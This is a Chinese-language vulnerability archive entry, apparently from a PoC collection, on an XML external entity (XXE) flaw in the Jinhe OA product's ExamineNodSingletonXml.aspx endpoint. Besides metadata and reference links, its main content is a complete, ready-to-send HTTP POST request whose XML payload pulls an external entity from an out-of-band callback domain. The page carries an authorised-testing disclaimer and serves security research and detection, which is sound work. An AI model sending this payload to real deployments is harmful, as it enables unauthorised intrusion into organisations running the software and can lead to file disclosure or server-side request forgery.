---
title: 金和OA ExamineNodSingletonXml.aspx XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 金和
product: 金和OA
published: '2025-10-24'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981677841238069248
biupoc_url: https://poc.biu.life/ti/Ypmj8DgjRic9OL4lmenMSn-6ZYlt8iFDekFNwiytlOpSXAag-ETad6Kt1EjgiCF_NUkIHWzOamfHPb4e7qD-NeeExgxJtds
references:
- https://mrxn.net/jswz/jhsoft-ExamineNodSingletonXml-xxe.html
- https://ddpoc.com/DVB-2025-10297.html
- https://cn-sec.com/archives/4622477.html
- https://mrxn.net/tag/XXE
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
---

# 金和OA ExamineNodSingletonXml.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ypmj8DgjRic9OL4lmenMSn-6ZYlt8iFDekFNwiytlOpSXAag-ETad6Kt1EjgiCF_NUkIHWzOamfHPb4e7qD-NeeExgxJtds) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-10-24
- **PoC 状态**：Public

## 描述

金和OA ExamineNodSingletonXml.aspx XXE漏洞

## PoC

```http
POST /c6/Jhsoft.Web.examinenod/ExamineNodSingletonXml.aspx/ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 168
User-Agent: Mozilla/5.0 (Kubuntu; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://d3vglcfmei5dln4e85a0onyj47uwt33ne.oast.online/xxe_test">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-examinenodsingletonxml-aspx-xxe漏洞.http`](../../pocs/2025/2025_金和oa-examinenodsingletonxml-aspx-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981677841238069248
- https://mrxn.net/jswz/jhsoft-ExamineNodSingletonXml-xxe.html
- https://ddpoc.com/DVB-2025-10297.html
- https://cn-sec.com/archives/4622477.html
- https://mrxn.net/tag/XXE
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
